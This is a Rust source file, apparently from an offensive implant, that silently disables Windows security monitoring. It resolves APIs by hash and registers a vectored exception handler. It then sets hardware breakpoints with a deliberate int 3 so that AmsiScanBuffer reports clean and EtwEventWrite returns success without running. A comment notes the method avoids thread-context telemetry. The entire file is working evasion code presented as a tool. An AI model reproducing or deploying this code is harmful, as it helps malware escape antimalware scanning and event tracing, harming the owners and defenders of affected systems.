use core::ffi::c_void;

use super::api_resolve;

// Module hashes
const NTDLL_HASH: u32 = api_resolve::djb2(b"ntdll.dll");
const AMSI_HASH: u32 = api_resolve::djb2(b"amsi.dll");

// Function hashes
const AMSI_SCAN_BUFFER_HASH: u32 = api_resolve::djb2(b"AmsiScanBuffer");
const ETW_EVENT_WRITE_HASH: u32 = api_resolve::djb2(b"EtwEventWrite");
const RTL_ADD_VEH_HASH: u32 = api_resolve::djb2(b"RtlAddVectoredExceptionHandler");

/// Addresses we've set breakpoints on — the VEH needs to know these.
static mut BP_AMSI_ADDR: usize = 0;
static mut BP_ETW_ADDR: usize = 0;

/// Pending DR values for the setup phase — written before `int 3`, read by VEH.
static mut PENDING_DR0: usize = 0;
static mut PENDING_DR1: usize = 0;
static mut SETUP_PENDING: bool = false;

/// Status codes
const EXCEPTION_CONTINUE_EXECUTION: i32 = -1;
const EXCEPTION_CONTINUE_SEARCH: i32 = 0;
const EXCEPTION_SINGLE_STEP: u32 = 0x80000004;
const EXCEPTION_BREAKPOINT: u32 = 0x80000003;

/// x64 CONTEXT structure (simplified — we only care about debug registers and Rip/Rax)
#[repr(C, align(16))]
struct CONTEXT {
    p1_home: u64,
    p2_home: u64,
    p3_home: u64,
    p4_home: u64,
    p5_home: u64,
    p6_home: u64,
    context_flags: u32,
    mx_csr: u32,
    seg_cs: u16,
    seg_ds: u16,
    seg_es: u16,
    seg_fs: u16,
    seg_gs: u16,
    seg_ss: u16,
    eflags: u32,
    dr0: u64,
    dr1: u64,
    dr2: u64,
    dr3: u64,
    dr6: u64,
    dr7: u64,
    rax: u64,
    rcx: u64,
    rdx: u64,
    rbx: u64,
    rsp: u64,
    rbp: u64,
    rsi: u64,
    rdi: u64,
    r8: u64,
    r9: u64,
    r10: u64,
    r11: u64,
    r12: u64,
    r13: u64,
    r14: u64,
    r15: u64,
    rip: u64,
    _fpsave: [u8; 512],
}

/// EXCEPTION_RECORD
#[repr(C)]
struct EXCEPTION_RECORD {
    exception_code: u32,
    exception_flags: u32,
    exception_record: *mut EXCEPTION_RECORD,
    exception_address: *mut c_void,
    number_parameters: u32,
    exception_information: [usize; 15],
}

/// EXCEPTION_POINTERS
#[repr(C)]
struct EXCEPTION_POINTERS {
    exception_record: *mut EXCEPTION_RECORD,
    context_record: *mut CONTEXT,
}

/// Vectored Exception Handler — handles two phases:
///
/// **Setup phase** (EXCEPTION_BREAKPOINT from our `int 3`):
///   Write pending DR0/DR1/DR7 values into the CONTEXT, advance RIP past
///   the `int 3` instruction, return CONTINUE_EXECUTION. The kernel applies
///   the modified context including debug registers.
///
/// **Runtime phase** (EXCEPTION_SINGLE_STEP from hw breakpoint hit):
///   When EtwEventWrite or AmsiScanBuffer is called, the hw breakpoint fires.
///   We set RAX = 0 (S_OK / STATUS_SUCCESS), simulate a `ret` (pop RIP from
///   stack), and return CONTINUE_EXECUTION. The function never executes.
unsafe extern "system" fn veh_handler(exception_info: *mut EXCEPTION_POINTERS) -> i32 {
    let record = &*(*exception_info).exception_record;
    let ctx = &mut *(*exception_info).context_record;

    // ── Setup phase: our deliberate int 3 ──────────────────────────
    if record.exception_code == EXCEPTION_BREAKPOINT && SETUP_PENDING {
        ctx.dr0 = PENDING_DR0 as u64;
        ctx.dr1 = PENDING_DR1 as u64;
        ctx.dr2 = 0;
        ctx.dr3 = 0;
        ctx.dr6 = 0;
        // DR7: enable DR0 local (bit 0) and DR1 local (bit 2),
        // execution breakpoints (R/W=00, LEN=00 for both).
        let mut dr7: u64 = 0;
        if PENDING_DR0 != 0 {
            dr7 |= 1 << 0; // DR0 local enable
        }
        if PENDING_DR1 != 0 {
            dr7 |= 1 << 2; // DR1 local enable
        }
        ctx.dr7 = dr7;
        ctx.rip += 1; // skip past the 1-byte int3 (0xCC)
        SETUP_PENDING = false;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    // ── Runtime phase: hardware breakpoint hit ─────────────────────
    if record.exception_code != EXCEPTION_SINGLE_STEP {
        return EXCEPTION_CONTINUE_SEARCH;
    }

    let rip = ctx.rip as usize;

    if rip == BP_AMSI_ADDR && BP_AMSI_ADDR != 0 {
        ctx.rax = 0; // S_OK — AMSI_RESULT_CLEAN
        ctx.rip = *(ctx.rsp as *const u64);
        ctx.rsp += 8;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    if rip == BP_ETW_ADDR && BP_ETW_ADDR != 0 {
        ctx.rax = 0; // STATUS_SUCCESS
        ctx.rip = *(ctx.rsp as *const u64);
        ctx.rsp += 8;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    EXCEPTION_CONTINUE_SEARCH
}

/// Set hardware breakpoints by triggering a deliberate exception.
///
/// Writes the target addresses into statics, sets a flag, then executes
/// `int 3`. The VEH catches the breakpoint exception and writes the DR
/// values into the CONTEXT before the kernel resumes execution here.
/// No NtSetContextThread — no ETW TI events.
#[cfg(target_arch = "x86_64")]
unsafe fn set_hw_breakpoints(amsi_addr: usize, etw_addr: usize) {
    PENDING_DR0 = amsi_addr;
    PENDING_DR1 = etw_addr;
    SETUP_PENDING = true;

    core::arch::asm!("int 3", options(nomem, nostack));
    // Execution resumes here after VEH returns EXCEPTION_CONTINUE_EXECUTION
}

/// Patch ETW — set hardware breakpoint on EtwEventWrite.
pub fn patch_etw() {
    unsafe {
        let ntdll = match api_resolve::get_module_by_hash(NTDLL_HASH) {
            Some(m) => m,
            None => return,
        };

        let etw_addr = match api_resolve::get_export_by_hash(ntdll, ETW_EVENT_WRITE_HASH) {
            Some(a) => a as usize,
            None => return,
        };

        BP_ETW_ADDR = etw_addr;

        static mut VEH_REGISTERED: bool = false;
        if !VEH_REGISTERED {
            register_veh();
            VEH_REGISTERED = true;
        }

        set_hw_breakpoints(BP_AMSI_ADDR, BP_ETW_ADDR);
    }
}

/// Patch AMSI — set hardware breakpoint on AmsiScanBuffer.
pub fn patch_amsi() {
    unsafe {
        let amsi = match api_resolve::get_module_by_hash(AMSI_HASH) {
            Some(m) => m,
            None => return, // AMSI not loaded, nothing to patch
        };

        let amsi_addr = match api_resolve::get_export_by_hash(amsi, AMSI_SCAN_BUFFER_HASH) {
            Some(a) => a as usize,
            None => return,
        };

        BP_AMSI_ADDR = amsi_addr;

        static mut VEH_REGISTERED: bool = false;
        if !VEH_REGISTERED {
            register_veh();
            VEH_REGISTERED = true;
        }

        set_hw_breakpoints(BP_AMSI_ADDR, BP_ETW_ADDR);
    }
}

/// Register our Vectored Exception Handler via dynamically resolved API.
unsafe fn register_veh() {
    let ntdll = match api_resolve::get_module_by_hash(NTDLL_HASH) {
        Some(m) => m,
        None => return,
    };

    let add_veh = match api_resolve::get_export_by_hash(ntdll, RTL_ADD_VEH_HASH) {
        Some(f) => f,
        None => return,
    };

    type AddVehFn = unsafe extern "system" fn(u32, unsafe extern "system" fn(*mut EXCEPTION_POINTERS) -> i32) -> *mut c_void;
    let add_veh_fn: AddVehFn = core::mem::transmute(add_veh);
    add_veh_fn(1, veh_handler);
}
